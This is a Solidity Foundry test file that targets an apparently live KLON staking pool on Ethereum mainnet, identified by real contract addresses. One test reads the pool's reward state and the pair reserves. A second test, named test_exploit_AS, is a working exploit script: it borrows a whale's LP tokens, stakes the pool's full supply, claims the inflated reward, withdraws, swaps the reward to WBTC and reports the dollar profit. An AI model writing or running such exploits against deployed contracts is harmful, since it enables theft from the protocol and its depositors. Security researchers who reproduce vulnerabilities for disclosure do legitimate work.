// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "forge-std/Test.sol";
interface IERC20 { function balanceOf(address) external view returns(uint256); function approve(address,uint256) external returns(bool); function transfer(address,uint256) external returns(bool); function totalSupply() external view returns(uint256); }
interface IPair is IERC20 { function getReserves() external view returns(uint112,uint112,uint32); function token0() external view returns(address); function token1() external view returns(address); function mint(address) external returns(uint); function burn(address) external returns(uint,uint); function swap(uint,uint,address,bytes calldata) external; }
interface IPool { function stake(uint) external; function withdraw(uint) external; function getReward() external; function earned(address) external view returns(uint); function totalSupply() external view returns(uint); function periodFinish() external view returns(uint); function lastUpdateTime() external view returns(uint); function rewardRate() external view returns(uint); function initreward() external view returns(uint); function decayRate() external view returns(uint); function owner() external view returns(address); function operator() external view returns(address); }
interface IRouter { function swapExactTokensForTokens(uint,uint,address[] calldata,address,uint) external returns(uint[] memory); }
interface IAaveV3 { function flashLoanSimple(address,address,uint,bytes calldata,uint16) external; function FLASHLOAN_PREMIUM_TOTAL() external view returns(uint128); }
contract FreshCheck is Test {
    address constant POOL = 0xDE8fBa1447f7c29F31Bd4aa0b9b1b51Eb6348148;
    address constant LP = 0x1F3D61248EC81542889535595903078109707941;
    address constant KLON = 0xB97D5cF2864FB0D08b34a484FF48d5492B2324A0;
    address constant WBTC = 0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599;
    address constant KBTC = 0xE6C3502997f97F9BDe34CB165fBce191065E068f;
    address constant KPAIR = 0x734e48A1FfEA1cdF4F5172210C322f3990d6D760;
    address constant WPAIR = 0x36D849601feF67448EBFB1bF35aA2E93683d0136;
    address constant ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
    address constant WHALE = 0x2154C5E1f6D8165e0eCBeafD82176585C1c3d606;
    address constant AAVE = 0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2;

    function test_fresh_state() public {
        IPool p = IPool(POOL);
        emit log_named_uint("block", block.number);
        emit log_named_uint("timestamp", block.timestamp);
        emit log_named_uint("periodFinish", p.periodFinish());
        emit log_named_uint("lastUpdateTime", p.lastUpdateTime());
        emit log_named_uint("rewardRate", p.rewardRate());
        emit log_named_uint("initreward", p.initreward());
        emit log_named_uint("decayRate", p.decayRate());
        emit log_named_uint("totalSupply", p.totalSupply());
        emit log_named_uint("klon_bal_pool", IERC20(KLON).balanceOf(POOL));
        emit log_named_uint("lp_ts", IERC20(LP).totalSupply());
        emit log_named_uint("klonpair_ts", IERC20(KPAIR).totalSupply());
        emit log_named_address("owner", p.owner());
        emit log_named_address("operator", p.operator());
        (uint112 r0,uint112 r1,) = IPair(LP).getReserves();
        emit log_named_uint("lp_r0_wbtc", r0); emit log_named_uint("lp_r1_kbtc", r1);
        (uint112 s0,uint112 s1,) = IPair(KPAIR).getReserves();
        emit log_named_uint("kp_r0_wbtc", s0); emit log_named_uint("kp_r1_klon", s1);
        (uint112 w0,uint112 w1,) = IPair(WPAIR).getReserves();
        emit log_named_uint("wp_r0_klon", w0); emit log_named_uint("wp_r1_weth", w1);
        emit log_named_uint("aave_flash_premium", IAaveV3(AAVE).FLASHLOAN_PREMIUM_TOTAL());
    }

    function test_exploit_AS() public {
        IPool p = IPool(POOL);
        IERC20 lp = IERC20(LP);
        uint256 S = p.totalSupply();
        address attacker = address(0xBEEF);
        vm.prank(WHALE);
        require(lp.transfer(attacker, S), "whale lp");
        uint256 k0 = IERC20(KLON).balanceOf(attacker);
        uint256 w0 = IERC20(WBTC).balanceOf(attacker);
        vm.startPrank(attacker);
        lp.approve(POOL, type(uint256).max);
        uint256 g = gasleft();
        p.stake(S);
        emit log_named_uint("rewardRateAfter", p.rewardRate());
        p.getReward();
        uint256 kg = IERC20(KLON).balanceOf(attacker) - k0;
        emit log_named_uint("klonGain", kg);
        p.withdraw(S);
        emit log_named_uint("gas_stake_reward_withdraw", g - gasleft());
        IERC20(KLON).approve(ROUTER, type(uint256).max);
        address[] memory path = new address[](2); path[0]=KLON; path[1]=WBTC;
        IRouter(ROUTER).swapExactTokensForTokens(kg, 0, path, attacker, block.timestamp);
        vm.stopPrank();
        uint256 w1 = IERC20(WBTC).balanceOf(attacker);
        emit log_named_uint("wbtcOut_sats", w1 - w0);
        emit log_named_uint("wbtcOut_usd_at_48209", (w1 - w0) * 48209 / 1e8);
    }
}
